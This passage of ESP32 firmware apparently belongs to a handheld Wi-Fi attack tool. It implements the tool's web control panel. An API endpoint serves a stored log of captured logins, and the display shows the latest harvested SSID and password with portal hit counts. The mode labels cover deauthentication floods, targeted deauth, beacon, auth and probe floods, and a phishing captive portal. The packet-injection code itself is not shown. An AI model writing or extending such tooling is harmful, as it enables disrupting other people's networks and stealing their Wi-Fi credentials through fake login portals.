    Preferences p;
    if (p.begin("cydsavedLogins", true)) {
      String log = p.getString("log", "");
      p.end();
      int start = 0;
      bool first = true;
      while (start < (int)log.length()) {
        int nl = log.indexOf('\n', start);
        if (nl < 0) nl = log.length();
        String line = log.substring(start, nl);
        if (line.length()) {
          if (!first) j += ",";
          first = false;
          j += "\"" + jsonEscape(line) + "\"";
        }
        start = nl + 1;
      }
    }
    j += "]";
    server.send(200, "application/json", j);
  });

  server.on("/api/bright", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    int v = server.arg("v").toInt();
    if (v < 0) v = 0;
    if (v > 255) v = 255;
    if (gUi) gUi->setBrightness((uint8_t)v);
    Preferences p;
    if (p.begin("cydset", false)) {
      if (v < 24) v = 24;
      p.putUChar("bright", (uint8_t)v);
      p.end();
    }
    server.send(200, "application/json", "{\"ok\":true}");
  });

  auto setHotspotPass = []() {
    if (!pairOk()) {
      server.send(403, "application/json", "{\"ok\":false}");
      return;
    }
    String v = server.hasArg("plain") ? server.arg("plain") : server.arg("v");
    v.trim();
    bool good = v.length() >= 8 && v.length() <= 10;
    for (size_t i = 0; good && i < v.length(); i++) {
      char c = v[i];
      if (c < 32 || c > 126) good = false;
    }
    if (!good) {
      server.send(200, "application/json",
                  "{\"ok\":false,\"err\":\"8-10 printable characters\"}");
      return;
    }
    Preferences p;
    bool ok = false;
    if (p.begin("cydweb", false)) {
      p.putString("pass", v);
      p.end();
      ok = true;
    }
    server.send(200, "application/json", ok ? "{\"ok\":true}" : "{\"ok\":false}");
  };
  server.on("/api/pass", HTTP_POST, setHotspotPass);

  server.on("/api/reboot", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    server.send(200, "application/json", "{\"ok\":true}");
    delay(250);
    ESP.restart();
  });

  server.on("/api/fun", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    String m = server.arg("m");
    if (m == "globe") gFx = 1;
    else if (m == "radar") gFx = 2;
    else if (m == "color") gFx = 3;
    else { gFx = 0; gFxRestore = true; }
    if (m.length()) gFxAng = 0;
    server.send(200, "application/json", "{\"ok\":true}");
  });

  server.on("/api/sd", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    if (!sdMount()) {
      server.send(200, "application/json", "{\"ok\":false,\"free\":0,\"total\":0,\"files\":[]}");
      return;
    }
    uint64_t tot = (uint64_t)SD.totalBytes(), used = (uint64_t)SD.usedBytes();
    uint64_t fre = tot > used ? tot - used : 0;
    char head[96];
    snprintf(head, sizeof(head), "{\"ok\":true,\"free\":%llu,\"total\":%llu,\"files\":[",
             (unsigned long long)fre, (unsigned long long)tot);
    String j = head;
    File root = SD.open("/");
    File f = root.openNextFile();
    int n = 0;
    while (f && n < 100) {
      if (n) j += ",";
      j += "{\"n\":\"" + jsonEscape(String(f.name())) + "\",\"s\":" +
           String((uint32_t)f.size()) + ",\"d\":" +
           String(f.isDirectory() ? "true" : "false") + "}";
      f.close();
      f = root.openNextFile();
      n++;
    }
    // The loop stops at 100: report truncation instead of pretending it is all.
    if (f) f.close();
    root.close();
    j += "],\"more\":" + String(n >= 100 ? "true" : "false") + "}";
    server.send(200, "application/json", j);
  });

  server.on("/api/save", HTTP_GET, []() {
    if (!pairOk()) { server.send(403, "application/json", "{\"ok\":false}"); return; }
    bool ok = false;
    if (sdMount()) {
      File f = SD.open("/cyd-log.txt", FILE_APPEND);
      if (f) {
        int count = 0;
        Preferences p;
        if (p.begin("cydsavedLogins", true)) {
          String log = p.getString("log", "");
          p.end();
          for (size_t i = 0; i < log.length(); i++)
            if (log[i] == '\n') count++;
        }
        f.printf("\n=== append %lu s ===\nfirmware %s\n"
                 "credentials on file: %d entries (not written to SD)\n",
                 (unsigned long)(millis() / 1000), CYDRA_VERSION, count);
        f.close();
        ok = true;
      }
    }
    server.send(200, "application/json", ok ? "{\"ok\":true}" : "{\"ok\":false}");
  });


  server.onNotFound([]() { server.send(404, "text/plain", "no"); });
}

}  // namespace

// --------------------------------------------------------------------------
// control(): bring up the phone AP and run the panel until TAP/BOOT
// --------------------------------------------------------------------------
void control(UI &ui) {
  TFT_eSPI &t = ui.tft();
  int W = t.width();

  gMode = M_IDLE;
  gPortalOn = false;
  gSent = 0;
  gMsg = "idle";
  gFx = 0;
  gFxRestore = false;
  gUi = &ui;

  String pass = readWebPass();
  WiFi.mode(WIFI_AP);
  WiFi.setSleep(false);
  bool ap = WiFi.softAP("CYDRA-CONTROL", pass.c_str(), 6, 0, 8);
  if (!ap) {
    t.fillScreen(C_BG);
    ui.header("WEB CTRL", true);
    t.setTextDatum(TL_DATUM);
    t.setTextColor(C_BAD, C_BG);
    t.drawString("AP FAILED", 12, 60, 3);
    ui.footer("TAP = BACK");
    int x, y;
    ui.waitTap(x, y, true);
    WiFi.mode(WIFI_OFF);
    return;
  }

  gApOn = true;
  gPairCode = String(1000 + (esp_random() % 9000));
  beginApi();
  server.begin();   // every control() visit reopens the listener

  auto drawInfo = [&]() {
    t.fillScreen(C_BG);
    ui.header("WEB CTRL", true);
    t.setTextDatum(TL_DATUM);
    t.setTextColor(C_MUTED, C_BG);
    t.drawString("SSID", 12, 42, 1);
    t.setTextColor(C_GREEN, C_BG);
    t.drawString("CYDRA-CONTROL", 12, 54, 2);

    t.setTextColor(C_MUTED, C_BG);
    t.drawString("PASSWORD", 12, 78, 1);
    t.setTextColor(C_TEXT, C_BG);
    t.drawString(pass.c_str(), 12, 90, 2);

    t.setTextColor(C_MUTED, C_BG);
    t.drawString("PANEL", 12, 116, 1);
    t.setTextColor(C_AMBER, C_BG);
    t.drawString("http://192.168.4.1:8080", 12, 128, 2);

    t.setTextColor(C_MUTED, C_BG);
    t.drawString("PAIR CODE", 12, 176, 1);
    t.setTextColor(C_AMBER, C_BG);
    t.drawString(gPairCode.c_str(), 12, 188, 3);
    t.setTextColor(C_MUTED, C_BG);
    t.drawString("dashboard asks once", 100, 194, 1);
    char lastS[40], lastP[40];
    if (wifi_tests::railNewest(lastS, sizeof(lastS), lastP, sizeof(lastP)) > 0) {
      char line[96], fit[96];
      snprintf(line, sizeof(line), "LAST %s / %s", lastS, lastP);
      ui.textFit(line, fit, sizeof(fit), W - 24, 1);
      t.setTextColor(C_AMBER, C_BG);
      t.drawString(fit, 12, 152, 1);
    } else {
      t.drawString("Portal takes over the AP; control stays on :8080.", 12, 152, 1);
    }

    ui.footer("TAP / BOOT = STOP");
  };
  drawInfo();

  uint32_t lastDraw = 0;
  while (digitalRead(0) == HIGH) {
    if (ui.backTapped()) break;
    server.handleClient();
    if (gPortalOn) portal.handleClient();
    tick();

    if (gFx) {
      fxFrame(ui);
      delay(28);
    } else if (gFxRestore) {
      gFxRestore = false;
      drawInfo();
      lastDraw = 0;
    } else if (millis() - lastDraw > 400) {
      lastDraw = millis();
      t.fillRect(0, 172, W, 50, C_BG);
      t.setTextDatum(TL_DATUM);
      t.setTextColor(C_MUTED, C_BG);
      t.drawString("MODE", 12, 173, 1);
      t.setTextColor(gMode == M_IDLE ? C_MUTED : C_BAD, C_BG);
      const char *mode = gPortalOn ? "PORTAL"
                         : gMode == M_DEAUTH_ALL ? "DEAUTH FLOOD"
                         : gMode == M_DEAUTH_AP ? "TARGET DEAUTH"
                         : gMode == M_BEACON ? "BEACON"
                         : gMode == M_AUTH ? "AUTH FLOOD"
                         : gMode == M_PROBE_LOAD ? "PROBE FLOOD"
                         : gMode == M_RECON_PROBE ? "PROBE SNIFF"
                         : gMode == M_RECON_CHAN ? "CHANNEL MAP"
                         : gMode == M_RECON_IDS ? "DEAUTH IDS" : "IDLE";
      t.drawString(mode, 12, 181, 2);

      // Pair code stays on screen: the 400 ms refresh used to wipe it.
      t.setTextColor(C_MUTED, C_BG);
      t.drawString("PAIR", 12, 199, 1);
      t.setTextColor(C_AMBER, C_BG);
      t.drawString(gPairCode.c_str(), 48, 197, 2);

      t.setTextColor(C_MUTED, C_BG);
      t.drawString("FRAMES", 190, 173, 1);
      t.setTextColor(C_AMBER, C_BG);
      char b[20];
      snprintf(b, sizeof(b), "%lu", (unsigned long)gSent);
      t.drawString(b, 190, 181, 2);

      t.setTextColor(C_MUTED, C_BG);
      snprintf(b, sizeof(b), "HITS %u", gPortalHits);
      t.drawString(b, 190, 199, 1);
    }

    if (ui.touch().pressed()) {
      ui.waitRelease(400);
      break;
    }
    delay(2);
  }

  // Tear everything down in the right order: portal, DNS, sniffer, radio.
  gApOn = false;
  if (gPortalOn) portalStop();
  else {
    stopAll();
    WiFi.softAPdisconnect(true);
  }
  portal.stop();
  dns.stop();
  server.stop();
  WiFi.mode(WIFI_OFF);
  while (digitalRead(0) == LOW) delay(10);
}

}  // namespace webui
